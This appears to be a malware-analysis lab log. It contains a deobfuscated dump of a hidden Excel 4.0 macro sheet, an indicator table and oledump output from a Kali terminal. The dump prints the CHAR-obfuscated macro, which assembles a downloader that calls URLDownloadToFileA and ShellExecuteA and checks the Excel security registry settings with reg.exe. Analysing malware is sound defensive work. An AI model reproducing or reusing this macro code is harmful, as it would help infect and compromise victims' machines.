' CSHykdYHv,J8,"FORMULA(G1&G2&G4&G5&G6&G7&G8&G9&G11&G12&G13&G14&G15&G16&G17&G18&G19&G21&G22&G23&G24&G25&G26&G28&G29&G30&G31&G32&G33&G34&G35&G36&G37&G38&G39&G40&G41&G42&G43&G44&G45&G46&G48&G49&G50&G52&G53&G54&G55&G56&G57&G59&G60&G61&G62&G63&G64&G65&G66&G67&G68&G69&G70&G71&G72&G73&G74&G75&G76&G77&G78&G79&G80&G81&G82&G83&G84&G85&G86&G87&G88&G89&G90&G91&G92&G93&G94&G95&G96&G97&G98&G99&G100&G101,K9)",""
' CSHykdYHv,A9,CHAR(46),""
' CSHykdYHv,B9,CHAR(46),""
' CSHykdYHv,C9,CHAR(46),""
' CSHykdYHv,D9,CHAR(46),""
' CSHykdYHv,E9,CHAR(85),""
' CSHykdYHv,F9,CHAR(114),""
' CSHykdYHv,G9,CHAR(34),""
' CSHykdYHv,H9,CHAR(104),""
' CSHykdYHv,I9,CHAR(70),""
' CSHykdYHv,J9,"FORMULA(H1&H2&H4&H5&H6&H7&H8&H9&H11&H12&H13&H14&H15&H16&H17&H18&H19&H21&H22&H23&H24&H25&H26&H28&H29&H30&H31&H32&H33&H34&H35&H36&H37&H38&H39&H40&H41&H42&H43&H44&H45&H46&H48&H49&H50&H52&H53&H54&H55&H56&H57&H59&H60&H61&H62&H63&H64&H65&H66&H67&H68&H69&H70&H71&H72&H73&H74&H75&H76&H77&H78&H79&H80&H81&H82&H83&H84&H85&H86&H87&H88&H89&H90&H91&H92&H93&H94&H95&H96&H97&H98&H99&H100&H101&H102&H103&H104&H105&H106&H107&H108&H109&H110&H111&H112&H113&H114&H115&H116&H117&H118&H119&H120&H121&H122&H123&H124&H125&H126&H127&H128&H129&H130&H131&H132&H133&H134&H135&H136&H137&H138&H139&H140&H141&H142&H143&H144&H145&H146,K11)",""
' CSHykdYHv,A10,CHAR(71),""
' CSHykdYHv,B10,[],""
' CSHykdYHv,C10,[],""
' CSHykdYHv,D10,[],""
' CSHykdYHv,E10,[],""
' CSHykdYHv,F10,[],""
' CSHykdYHv,G10,[],""
' CSHykdYHv,H10,[],""
' CSHykdYHv,I10,[],""
' CSHykdYHv,A11,CHAR(87),""
' CSHykdYHv,B11,CHAR(87),""
' CSHykdYHv,C11,CHAR(87),""
' CSHykdYHv,D11,CHAR(87),""
' CSHykdYHv,E11,CHAR(77),""
' CSHykdYHv,F11,CHAR(108)&CHAR(109),""
' CSHykdYHv,G11,CHAR(84),""
' CSHykdYHv,H11,CHAR(101),""
' CSHykdYHv,I11,CHAR(65),""
' CSHykdYHv,J11,"FORMULA(I1&I2&I4&I5&I6&I7&I8&I9&I11&I12&I13&I14&I15,K12)",""
' CSHykdYHv,A12,CHAR(79),""
' CSHykdYHv,B12,CHAR(79),""
' CSHykdYHv,C12,CHAR(79),""
' CSHykdYHv,D12,CHAR(79),""
' CSHykdYHv,E12,CHAR(66),""
' CSHykdYHv,F12,CHAR(111),""
' CSHykdYHv,G12,CHAR(104),""
' CSHykdYHv,H12,CHAR(108),""
' CSHykdYHv,I12,CHAR(76),""
' CSHykdYHv,J12,"WORKBOOK.HIDE("CSHykdYHvi",TRUE)",""
' CSHykdYHv,A13,CHAR(82),""
' CSHykdYHv,B13,CHAR(82),""
' CSHykdYHv,C13,CHAR(82),""
' CSHykdYHv,D13,CHAR(82),""
' CSHykdYHv,E13,CHAR(69),""
' CSHykdYHv,F13,CHAR(110),""
' CSHykdYHv,G13,CHAR(101),""
' CSHykdYHv,H13,CHAR(108),""
' CSHykdYHv,I13,CHAR(83),""
' CSHykdYHv,J13,GOTO(K2),""
' CSHykdYHv,A14,CHAR(75),""
' CSHykdYHv,B14,CHAR(75),""
' CSHykdYHv,C14,CHAR(75),""
' CSHykdYHv,D14,CHAR(75),""
' CSHykdYHv,E14,CHAR(82),""
' CSHykdYHv,F14,CHAR(34),""
' CSHykdYHv,G14,CHAR(32),""
' CSHykdYHv,H14,CHAR(51)&CHAR(50),""
' CSHykdYHv,I14,CHAR(69),""
' CSHykdYHv,A15,CHAR(83),""
' CSHykdYHv,B15,CHAR(83),""
' CSHykdYHv,C15,CHAR(83),""
' CSHykdYHv,D15,CHAR(83),""
' CSHykdYHv,E15,CHAR(40),""
' CSHykdYHv,F15,CHAR(44),""
' CSHykdYHv,G15,CHAR(119),""
' CSHykdYHv,H15,CHAR(34),""
' CSHykdYHv,I15,CHAR(41),""
' CSHykdYHv,A16,CHAR(80),""
' CSHykdYHv,B16,CHAR(80),""
' CSHykdYHv,C16,CHAR(80),""
' CSHykdYHv,D16,CHAR(80),""
' CSHykdYHv,E16,CHAR(83),""
' CSHykdYHv,F16,CHAR(34)&CHAR(85),""
' CSHykdYHv,G16,CHAR(111),""
' CSHykdYHv,H16,CHAR(44),""
' CSHykdYHv,A17,CHAR(65),""
' CSHykdYHv,B17,CHAR(65),""
' CSHykdYHv,C17,CHAR(65),""
' CSHykdYHv,D17,CHAR(65),""
' CSHykdYHv,E17,CHAR(69),""
' CSHykdYHv,F17,CHAR(82),""
' CSHykdYHv,G17,CHAR(114),""
' CSHykdYHv,H17,CHAR(34),""
' CSHykdYHv,A18,CHAR(67),""
' CSHykdYHv,B18,CHAR(67),""
' CSHykdYHv,C18,CHAR(67),""
' CSHykdYHv,D18,CHAR(67),""
' CSHykdYHv,E18,CHAR(65),""
' CSHykdYHv,F18,CHAR(76),""
' CSHykdYHv,G18,CHAR(107),""
' CSHykdYHv,H18,CHAR(83)&CHAR(104),""
' CSHykdYHv,A19,CHAR(69),""
' CSHykdYHv,B19,CHAR(69),""
' CSHykdYHv,C19,CHAR(69),""
' CSHykdYHv,D19,CHAR(69),""
' CSHykdYHv,E19,CHAR(82),""
' CSHykdYHv,F19,CHAR(68),""
' CSHykdYHv,G19,CHAR(98),""
' CSHykdYHv,H19,CHAR(101),""
' CSHykdYHv,A20,CHAR(102),""
' CSHykdYHv,B20,[],""
' CSHykdYHv,C20,[],""
' CSHykdYHv,D20,[],""
' CSHykdYHv,E20,[],""
' CSHykdYHv,F20,[],""
' CSHykdYHv,G20,[],""
' CSHykdYHv,H20,[],""
' CSHykdYHv,A21,CHAR(40),""
' CSHykdYHv,B21,CHAR(40),""
' CSHykdYHv,C21,CHAR(40),""
' CSHykdYHv,D21,CHAR(40),""
' CSHykdYHv,E21,CHAR(67),""
' CSHykdYHv,F21,CHAR(111),""
' CSHykdYHv,G21,CHAR(111),""
' CSHykdYHv,H21,CHAR(108),""
' CSHykdYHv,A22,CHAR(49),""
' CSHykdYHv,B22,CHAR(49),""
' CSHykdYHv,C22,CHAR(49),""
' CSHykdYHv,D22,CHAR(52),""
' CSHykdYHv,E22,CHAR(72),""
' CSHykdYHv,F22,CHAR(119)&CHAR(110),""
' CSHykdYHv,G22,CHAR(111),""
' CSHykdYHv,H22,CHAR(108),""
' CSHykdYHv,A23,CHAR(51),""
' CSHykdYHv,B23,CHAR(52),""
' CSHykdYHv,C23,CHAR(57),""
' CSHykdYHv,D23,CHAR(50),""
' CSHykdYHv,E23,CHAR(40),""
' CSHykdYHv,F23,CHAR(108),""
' CSHykdYHv,G23,CHAR(107),""
' CSHykdYHv,H23,CHAR(69),""
' CSHykdYHv,A24,CHAR(41),""
' CSHykdYHv,B24,CHAR(41),""
' CSHykdYHv,C24,CHAR(41),""
' CSHykdYHv,D24,CHAR(41),""
' CSHykdYHv,E24,CHAR(34),""
' CSHykdYHv,F24,CHAR(111),""
' CSHykdYHv,G24,CHAR(32),""
' CSHykdYHv,H24,CHAR(120)&CHAR(101),""
' CSHykdYHv,A25,CHAR(60),""
' CSHykdYHv,B25,CHAR(60),""
' CSHykdYHv,C25,CHAR(44),""
' CSHykdYHv,D25,CHAR(44),""
' CSHykdYHv,E25,CHAR(87),""
' CSHykdYHv,F25,CHAR(97),""
' CSHykdYHv,G25,CHAR(99),""
' CSHykdYHv,H25,CHAR(99),""
' CSHykdYHv,A26,CHAR(55),""
' CSHykdYHv,B26,CHAR(51),""
' CSHykdYHv,C26,CHAR(44),""
' CSHykdYHv,D26,CHAR(44),""
' CSHykdYHv,E26,CHAR(105),""
' CSHykdYHv,F26,CHAR(100),""
' CSHykdYHv,G26,CHAR(97),""
' CSHykdYHv,H26,CHAR(117),""
' CSHykdYHv,A27,[],""
' CSHykdYHv,B27,[],""
' CSHykdYHv,C27,[],""
' CSHykdYHv,D27,[],""
' CSHykdYHv,E27,[],""
' CSHykdYHv,F27,[],""
' CSHykdYHv,G27,[],""
' CSHykdYHv,H27,[],""
' CSHykdYHv,A28,CHAR(55),""
' CSHykdYHv,B28,CHAR(56),""
' CSHykdYHv,C28,CHAR(67),""
' CSHykdYHv,D28,CHAR(67),""
' CSHykdYHv,E28,CHAR(110),""
' CSHykdYHv,F28,CHAR(84)&CHAR(111),""
' CSHykdYHv,G28,CHAR(110),""
' CSHykdYHv,H28,CHAR(116),""
' CSHykdYHv,A29,CHAR(48),""
' CSHykdYHv,B29,CHAR(49),""
' CSHykdYHv,C29,CHAR(76),""
' CSHykdYHv,D29,CHAR(76),""
' CSHykdYHv,E29,CHAR(100),""
' CSHykdYHv,F29,CHAR(70),""
' CSHykdYHv,G29,CHAR(110),""
' CSHykdYHv,H29,CHAR(101),""
' CSHykdYHv,A30,CHAR(44),""
' CSHykdYHv,B30,CHAR(44),""
' CSHykdYHv,C30,CHAR(79),""
' CSHykdYHv,D30,CHAR(79),""
' CSHykdYHv,E30,CHAR(111),""
' CSHykdYHv,F30,CHAR(105),""
' CSHykdYHv,G30,CHAR(111),""
' CSHykdYHv,H30,CHAR(65),""
' CSHykdYHv,A31,CHAR(32),""
' CSHykdYHv,B31,CHAR(32),""
' CSHykdYHv,C31,CHAR(83),""
' CSHykdYHv,D31,CHAR(83),""
' CSHykdYHv,E31,CHAR(119),""
' CSHykdYHv,F31,CHAR(108),""
' CSHykdYHv,G31,CHAR(116),""
' CSHykdYHv,H31,CHAR(34),""
' CSHykdYHv,A32,CHAR(67),""
' CSHykdYHv,B32,CHAR(67),""
' CSHykdYHv,C32,CHAR(69),""
' CSHykdYHv,D32,CHAR(69),""
' CSHykdYHv,E32,CHAR(115),""
' CSHykdYHv,F32,CHAR(101),""
' CSHykdYHv,G32,CHAR(32),""
' CSHykdYHv,H32,CHAR(44),""
' CSHykdYHv,A33,CHAR(76),""
' CSHykdYHv,B33,CHAR(76),""
' CSHykdYHv,C33,CHAR(40),""
' CSHykdYHv,D33,CHAR(40),""
' CSHykdYHv,E33,CHAR(34),""
' CSHykdYHv,F33,CHAR(65)&CHAR(34),""
' CSHykdYHv,G33,CHAR(98),""
' CSHykdYHv,H33,CHAR(34),""
' CSHykdYHv,A34,CHAR(79),""
' CSHykdYHv,B34,CHAR(79),""
' CSHykdYHv,C34,CHAR(84),""
' CSHykdYHv,D34,CHAR(84),""
' CSHykdYHv,E34,CHAR(44),""
' CSHykdYHv,F34,CHAR(44),""
' CSHykdYHv,G34,CHAR(101),""
' CSHykdYHv,H34,CHAR(74)&CHAR(74),""
' CSHykdYHv,A35,CHAR(83),""
' CSHykdYHv,B35,CHAR(83),""
' CSHykdYHv,C35,CHAR(82),""
' CSHykdYHv,D35,CHAR(82),""
' CSHykdYHv,E35,CHAR(71),""
' CSHykdYHv,F35,CHAR(34),""
' CSHykdYHv,G35,CHAR(32),""
' CSHykdYHv,H35,CHAR(67),""
' CSHykdYHv,A36,CHAR(69),""
' CSHykdYHv,B36,CHAR(69),""
' CSHykdYHv,C36,CHAR(85),""
' CSHykdYHv,D36,CHAR(85),""
' CSHykdYHv,E36,CHAR(69),""
' CSHykdYHv,F36,CHAR(74),""
' CSHykdYHv,G36,CHAR(111),""
' CSHykdYHv,H36,CHAR(67),""
' CSHykdYHv,A37,CHAR(40),""
' CSHykdYHv,B37,CHAR(40),""
' CSHykdYHv,C37,CHAR(69),""
' CSHykdYHv,D37,CHAR(69),""
' CSHykdYHv,E37,CHAR(84),""
' CSHykdYHv,F37,CHAR(74)&CHAR(67),""
' CSHykdYHv,G37,CHAR(112),""
' CSHykdYHv,H37,CHAR(67),""
' CSHykdYHv,A38,CHAR(70),""
' CSHykdYHv,B38,CHAR(70),""
' CSHykdYHv,C38,CHAR(41),""
' CSHykdYHv,D38,CHAR(41),""
' CSHykdYHv,E38,CHAR(46),""
' CSHykdYHv,F38,CHAR(67),""
' CSHykdYHv,G38,CHAR(101),""
' CSHykdYHv,H38,CHAR(74),""
' CSHykdYHv,A39,CHAR(65),""
' CSHykdYHv,B39,CHAR(65),""
' CSHykdYHv,C39,CHAR(41),""
' CSHykdYHv,D39,CHAR(41),""
' CSHykdYHv,E39,CHAR(87),""
' CSHykdYHv,F39,CHAR(74),""
' CSHykdYHv,G39,CHAR(110),""
' CSHykdYHv,H39,CHAR(74)&CHAR(34),""
' CSHykdYHv,A40,CHAR(76),""
' CSHykdYHv,B40,CHAR(76),""
' CSHykdYHv,E40,CHAR(79),""
' CSHykdYHv,F40,CHAR(74),""
' CSHykdYHv,G40,CHAR(101),""
' CSHykdYHv,H40,CHAR(44),""
' CSHykdYHv,A41,CHAR(83),""
' CSHykdYHv,B41,CHAR(83),""
' CSHykdYHv,E41,CHAR(82),""
' CSHykdYHv,F41,CHAR(34),""
' CSHykdYHv,G41,CHAR(100),""
' CSHykdYHv,H41,CHAR(48),""
' CSHykdYHv,A42,CHAR(69),""
' CSHykdYHv,B42,CHAR(69),""
' CSHykdYHv,E42,CHAR(75),""
' CSHykdYHv,F42,CHAR(44),""
' CSHykdYHv,G42,CHAR(32),""
' CSHykdYHv,H42,CHAR(44),""
' CSHykdYHv,A43,CHAR(41),""
' CSHykdYHv,B43,CHAR(41),""
' CSHykdYHv,E43,CHAR(83),""
' CSHykdYHv,F43,CHAR(48),""
' CSHykdYHv,G43,CHAR(111),""
' CSHykdYHv,H43,CHAR(34),""
' CSHykdYHv,A44,CHAR(44),""
' CSHykdYHv,B44,CHAR(44),""
' CSHykdYHv,E44,CHAR(80),""
' CSHykdYHv,F44,CHAR(44)&CHAR(34),""
' CSHykdYHv,G44,CHAR(114),""
' CSHykdYHv,H44,CHAR(111),""
' CSHykdYHv,A45,CHAR(41),""
' CSHykdYHv,B45,CHAR(41),""
' CSHykdYHv,E45,CHAR(65),""
' CSHykdYHv,F45,CHAR(104),""
' CSHykdYHv,G45,CHAR(32),""
' CSHykdYHv,H45,CHAR(112)&CHAR(101),""
' CSHykdYHv,E46,CHAR(67),""
' CSHykdYHv,F46,CHAR(116),""
' CSHykdYHv,G46,CHAR(114),""
' CSHykdYHv,H46,CHAR(110),""
' CSHykdYHv,E47,CHAR(85),""
' CSHykdYHv,F47,CHAR(85),""
' CSHykdYHv,G47,CHAR(85),""
' CSHykdYHv,H47,CHAR(85),""
' CSHykdYHv,E48,CHAR(69),""
' CSHykdYHv,F48,CHAR(116),""
' CSHykdYHv,G48,CHAR(101),""
' CSHykdYHv,H48,CHAR(34),""
' CSHykdYHv,E49,CHAR(40),""
' CSHykdYHv,F49,CHAR(112),""
' CSHykdYHv,G49,CHAR(112),""
' CSHykdYHv,H49,CHAR(44),""
' CSHykdYHv,E50,CHAR(49),""
' CSHykdYHv,F50,CHAR(115),""
' CSHykdYHv,G50,CHAR(97),""
' CSHykdYHv,H50,CHAR(34),""
' CSHykdYHv,E51,CHAR(69),""
' CSHykdYHv,F51,CHAR(69),""
' CSHykdYHv,G51,CHAR(69),""
' CSHykdYHv,H51,CHAR(69),""
' CSHykdYHv,E52,CHAR(41),""
' CSHykdYHv,F52,CHAR(58)&CHAR(47),""
' CSHykdYHv,G52,CHAR(105),""
' CSHykdYHv,H52,CHAR(67),""
' CSHykdYHv,E53,CHAR(41),""
' CSHykdYHv,F53,CHAR(47),""
' CSHykdYHv,G53,CHAR(114),""
' CSHykdYHv,H53,CHAR(58)&CHAR(92),""
' CSHykdYHv,E54,CHAR(41),""
' CSHykdYHv,F54,CHAR(101),""
' CSHykdYHv,G54,CHAR(101),""
' CSHykdYHv,H54,CHAR(87),""
' CSHykdYHv,E55,CHAR(44),""
' CSHykdYHv,F55,CHAR(116)&CHAR(104),""
' CSHykdYHv,G55,CHAR(100),""
' CSHykdYHv,H55,CHAR(105),""
' CSHykdYHv,E56,CHAR(32),""
' CSHykdYHv,F56,CHAR(101),""
' CSHykdYHv,G56,CHAR(32),""
' CSHykdYHv,H56,CHAR(110),""
' CSHykdYHv,E57,CHAR(44),""
' CSHykdYHv,F57,CHAR(108),""
' CSHykdYHv,G57,CHAR(98),""
' CSHykdYHv,H57,CHAR(100),""
' CSHykdYHv,E58,CHAR(65),""
' CSHykdYHv,F58,CHAR(65),""
' CSHykdYHv,G58,CHAR(65),""
' CSHykdYHv,H58,CHAR(65),""
' CSHykdYHv,E59,CHAR(67),""
' CSHykdYHv,F59,CHAR(101),""
' CSHykdYHv,G59,CHAR(121),""
' CSHykdYHv,H59,CHAR(111),""
' CSHykdYHv,E60,CHAR(76),""
' CSHykdYHv,F60,CHAR(110)&CHAR(101),""
' CSHykdYHv,G60,CHAR(32),""
' CSHykdYHv,H60,CHAR(119),""
' CSHykdYHv,E61,CHAR(79),""
' CSHykdYHv,F61,CHAR(99),""
' CSHykdYHv,G61,CHAR(77),""
' CSHykdYHv,H61,CHAR(115)&CHAR(92),""
' CSHykdYHv,E62,CHAR(83),""
' CSHykdYHv,F62,CHAR(114),""
' CSHykdYHv,G62,CHAR(105),""
' CSHykdYHv,H62,CHAR(115),""
' CSHykdYHv,E63,CHAR(69),""
' CSHykdYHv,F63,CHAR(97)&CHAR(99),""
' CSHykdYHv,G63,CHAR(99),""
' CSHykdYHv,H63,CHAR(121),""
' CSHykdYHv,E64,CHAR(40),""
' CSHykdYHv,F64,CHAR(101),""
' CSHykdYHv,G64,CHAR(114),""
' CSHykdYHv,H64,CHAR(115),""
' CSHykdYHv,E65,CHAR(84),""
' CSHykdYHv,F65,CHAR(46),""
' CSHykdYHv,G65,CHAR(111),""
' CSHykdYHv,H65,CHAR(116),""
' CSHykdYHv,E66,CHAR(82),""
' CSHykdYHv,F66,CHAR(120),""
' CSHykdYHv,G66,CHAR(115),""
' CSHykdYHv,H66,CHAR(101),""
' CSHykdYHv,E67,CHAR(85),""
' CSHykdYHv,F67,CHAR(121),""
' CSHykdYHv,G67,CHAR(111),""
' CSHykdYHv,H67,CHAR(109),""
' CSHykdYHv,E68,CHAR(69),""
' CSHykdYHv,F68,CHAR(122),""
' CSHykdYHv,G68,CHAR(102),""
' CSHykdYHv,H68,CHAR(51)&CHAR(50),""
' CSHykdYHv,E69,CHAR(41),""
' CSHykdYHv,F69,CHAR(47),""
' CSHykdYHv,G69,CHAR(116),""
' CSHykdYHv,H69,CHAR(92),""
' CSHykdYHv,E70,CHAR(41),""
' CSHykdYHv,F70,CHAR(102),""
' CSHykdYHv,G70,CHAR(32),""
' CSHykdYHv,H70,CHAR(114),""
' CSHykdYHv,F71,CHAR(98),""
' CSHykdYHv,G71,CHAR(69),""
' CSHykdYHv,H71,CHAR(117),""
' CSHykdYHv,F72,CHAR(98),""
' CSHykdYHv,G72,CHAR(120),""
' CSHykdYHv,H72,CHAR(110),""
' CSHykdYHv,F73,CHAR(51),""
' CSHykdYHv,G73,CHAR(99),""
' CSHykdYHv,H73,CHAR(100),""
' CSHykdYHv,F74,CHAR(34),""
' CSHykdYHv,G74,CHAR(101),""
' CSHykdYHv,H74,CHAR(108),""
' CSHykdYHv,F75,CHAR(44),""
' CSHykdYHv,G75,CHAR(108),""
' CSHykdYHv,H75,CHAR(108)&CHAR(51),""
' CSHykdYHv,F76,CHAR(34),""
' CSHykdYHv,G76,CHAR(32),""
' CSHykdYHv,H76,CHAR(50),""
' CSHykdYHv,F77,CHAR(99),""
' CSHykdYHv,G77,CHAR(98),""
' CSHykdYHv,H77,CHAR(46),""
' CSHykdYHv,F78,CHAR(58),""
' CSHykdYHv,G78,CHAR(101),""
' CSHykdYHv,H78,CHAR(101),""
' CSHykdYHv,F79,CHAR(92),""
' CSHykdYHv,G79,CHAR(99),""
' CSHykdYHv,H79,CHAR(120),""
' CSHykdYHv,F80,CHAR(85),""
' CSHykdYHv,G80,CHAR(97),""
' CSHykdYHv,H80,CHAR(101),""
' CSHykdYHv,F81,CHAR(115)&CHAR(101),""
' CSHykdYHv,G81,CHAR(117),""
' CSHykdYHv,H81,CHAR(34)&CHAR(44),""
' CSHykdYHv,F82,CHAR(114),""
' CSHykdYHv,G82,CHAR(115),""
' CSHykdYHv,H82,CHAR(34),""
' CSHykdYHv,F83,CHAR(115),""
' CSHykdYHv,G83,CHAR(101),""
' CSHykdYHv,H83,CHAR(99),""
' CSHykdYHv,F84,CHAR(92),""
' CSHykdYHv,G84,CHAR(32),""
' CSHykdYHv,H84,CHAR(58),""
' CSHykdYHv,F85,CHAR(80),""
' CSHykdYHv,G85,CHAR(105),""
' CSHykdYHv,H85,CHAR(92),""
' CSHykdYHv,F86,CHAR(117),""
' CSHykdYHv,G86,CHAR(116),""
' CSHykdYHv,H86,CHAR(85),""
' CSHykdYHv,F87,CHAR(98),""
' CSHykdYHv,G87,CHAR(39),""
' CSHykdYHv,H87,CHAR(115)&CHAR(101),""
' CSHykdYHv,F88,CHAR(108),""
' CSHykdYHv,G88,CHAR(115),""
' CSHykdYHv,H88,CHAR(114),""
' CSHykdYHv,F89,CHAR(105)&CHAR(99),""
' CSHykdYHv,G89,CHAR(32),""
' CSHykdYHv,H89,CHAR(115),""
' CSHykdYHv,F90,CHAR(92),""
' CSHykdYHv,G90,CHAR(99),""
' CSHykdYHv,H90,CHAR(92),""
' CSHykdYHv,F91,CHAR(98),""
' CSHykdYHv,G91,CHAR(111),""
' CSHykdYHv,H91,CHAR(80),""
' CSHykdYHv,F92,CHAR(109),""
' CSHykdYHv,G92,CHAR(114),""
' CSHykdYHv,H92,CHAR(117),""
' CSHykdYHv,F93,CHAR(106),""
' CSHykdYHv,G93,CHAR(114),""
' CSHykdYHv,H93,CHAR(98),""
' CSHykdYHv,F94,CHAR(110),""
' CSHykdYHv,G94,CHAR(117),""
' CSHykdYHv,H94,CHAR(108),""
' CSHykdYHv,F95,CHAR(53)&CHAR(101),""
' CSHykdYHv,G95,CHAR(112),""
' CSHykdYHv,H95,CHAR(105)&CHAR(99),""
' CSHykdYHv,F96,CHAR(102),""
' CSHykdYHv,G96,CHAR(116),""
' CSHykdYHv,H96,CHAR(92),""
' CSHykdYHv,F97,CHAR(46),""
' CSHykdYHv,G97,CHAR(46),""
' CSHykdYHv,H97,CHAR(98),""
' CSHykdYHv,F98,CHAR(104),""
' CSHykdYHv,G98,CHAR(34),""
' CSHykdYHv,H98,CHAR(109),""
' CSHykdYHv,F99,CHAR(116),""
' CSHykdYHv,G99,CHAR(44),""
' CSHykdYHv,H99,CHAR(106),""
' CSHykdYHv,F100,CHAR(109),""
' CSHykdYHv,G100,CHAR(50),""
' CSHykdYHv,H100,CHAR(110),""
' CSHykdYHv,F101,CHAR(108),""
' CSHykdYHv,G101,CHAR(41),""
' CSHykdYHv,H101,CHAR(53)&CHAR(101),""
' CSHykdYHv,F102,CHAR(34),""
' CSHykdYHv,H102,CHAR(102),""
' CSHykdYHv,F103,CHAR(44)&CHAR(48),""
' CSHykdYHv,H103,CHAR(46),""
' CSHykdYHv,F104,CHAR(44),""
' CSHykdYHv,H104,CHAR(104),""
' CSHykdYHv,F105,CHAR(48),""
' CSHykdYHv,H105,CHAR(116),""
' CSHykdYHv,F106,CHAR(41),""
' CSHykdYHv,H106,CHAR(109),""
' CSHykdYHv,H107,CHAR(108),""
' CSHykdYHv,H108,CHAR(44),""
' CSHykdYHv,H109,CHAR(68)&CHAR(108),""
' CSHykdYHv,H110,CHAR(108),""
' CSHykdYHv,H111,CHAR(82),""
' CSHykdYHv,H112,CHAR(101),""
' CSHykdYHv,H113,CHAR(103),""
' CSHykdYHv,H114,CHAR(105),""
' CSHykdYHv,H115,CHAR(115),""
' CSHykdYHv,H116,CHAR(116)&CHAR(101),""
' CSHykdYHv,H117,CHAR(114),""
' CSHykdYHv,H118,CHAR(83),""
' CSHykdYHv,H119,CHAR(101),""
' CSHykdYHv,H120,CHAR(114),""
' CSHykdYHv,H121,CHAR(118),""
' CSHykdYHv,H122,CHAR(101),""
' CSHykdYHv,H123,CHAR(114),""
' CSHykdYHv,H124,CHAR(34)&CHAR(44),""
' CSHykdYHv,H125,CHAR(48),""
' CSHykdYHv,H126,CHAR(44),""
' CSHykdYHv,H127,CHAR(53),""
' CSHykdYHv,H128,CHAR(41),""
' CSHykdYHv,J727,"CALL("Shell32","ShellExecuteA","JJCCCJJ",0,"open","C:\Windows\system32\reg.exe","EXPORT HKCU\Software\Microsoft\Office\"&GET.WORKSPACE(2)&"\Excel\Security c:\users\public\1.reg /y",0,5)",""
' CSHykdYHv,J728,WAIT(NOW()+"00:00:03"),""
' CSHykdYHv,J729,FOPEN("c:\users\public\1.reg"),""
' CSHykdYHv,J730,"FPOS(J729,215)",""
' CSHykdYHv,J731,"['J729', 'FREAD(255)']",""
' CSHykdYHv,J732,FCLOSE(J729),""
' CSHykdYHv,J733,FILE.DELETE("c:\users\public\1.reg"),""
' CSHykdYHv,J734,"IF(ISNUMBER(SEARCH("0001",J731)),CLOSE(FALSE),GOTO(J1))",""
+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|AutoExec  |Auto_Open           |Runs when the Excel Workbook is opened       |
|Suspicious|open                |May open a file                              |
|Suspicious|ShellExecuteA       |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|Shell32             |May run an executable file or a system       |
|          |                    |command                                      |
|Suspicious|CALL                |May call a DLL using Excel 4 Macros (XLM/XLF)|
|Suspicious|Windows             |May enumerate application windows (if        |
|          |                    |combined with Shell.Application object)      |
|IOC       |reg.exe             |Executable file name                         |
|IOC       |1.reg               |Executable file name                         |
|Suspicious|XLM macro           |XLM macro found. It may contain malicious    |
|          |                    |code                                         |
+----------+--------------------+---------------------------------------------+


┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$ wget https://raw.githubusercontent.com/DidierStevens/DidierStevensSuite/master/oledump.py
--2024-09-14 11:02:34--  https://raw.githubusercontent.com/DidierStevens/DidierStevensSuite/master/oledump.py
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 185.199.111.133, 185.199.110.133, 185.199.109.133, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|185.199.111.133|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 110409 (108K) [text/plain]
Saving to: ‘oledump.py’

oledump.py                                                 100%[=======================================================================================================================================>] 107.82K  --.-KB/s    in 0.01s

2024-09-14 11:02:34 (7.36 MB/s) - ‘oledump.py’ saved [110409/110409]


┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$ wget https://raw.githubusercontent.com/DidierStevens/DidierStevensSuite/master/plugin_biff.py
--2024-09-14 11:19:05--  https://raw.githubusercontent.com/DidierStevens/DidierStevensSuite/master/plugin_biff.py
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 185.199.111.133, 185.199.110.133, 185.199.109.133, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|185.199.111.133|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 945810 (924K) [text/plain]
Saving to: ‘plugin_biff.py’

plugin_biff.py                                           100%[=======================================================================================================================================>] 923.64K  --.-KB/s    in 0.07s

2024-09-14 11:19:05 (13.0 MB/s) - ‘plugin_biff.py’ saved [945810/945810]


┌──(kali㉿kali)-[~/Downloads/c38-xlm-macros]
└─$ python oledump.py sample1-decrypted.bin -p plugin_biff.py --pluginoptions '-x'
  1:       114 '\x01CompObj'
  2:       368 '\x05DocumentSummaryInformation'
  3:       200 '\x05SummaryInformation'
  4:     92329 'Workbook'
               Plugin: BIFF plugin
                 0085     25 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, hidden - SOCWNEScLLxkLhtJp
                 0085     25 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, hidden - OHqYbvYcqmWjJJjsF
                 0085     14 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, hidden - Macro2
                 0085     14 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, hidden - Macro3
                 0085     14 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, hidden - Macro4
                 0085     14 BOUNDSHEET : Sheet Information - Excel 4.0 macro sheet, hidden - Macro5
                 0085     14 BOUNDSHEET : Sheet Information - worksheet or dialog sheet, visible - Sheet1
                 0085     14 BOUNDSHEET : Sheet Information - worksheet or dialog sheet, visible - Sheet2
                 0085     14 BOUNDSHEET : Sheet Information - worksheet or dialog sheet, visible - Sheet3
                 0018     23 LABEL : Cell Value, String Constant - built-in-name 1 Auto_Open len=7 ptgRef3d SOCWNEScLLxkLhtJp!R1275C1
                 0006     34 FORMULA : Cell Formula - R8C156 len=12 ptgRefV R1268C216 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R10C131 len=9 ptgRef R1860C75 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R10C194 len=12 ptgRefV R1254C9 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R11C112 len=9 ptgRef R779C64 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R11C194 len=9 ptgRef R1598C194 ptgFuncVarV args 1 func RUN (0x8011)
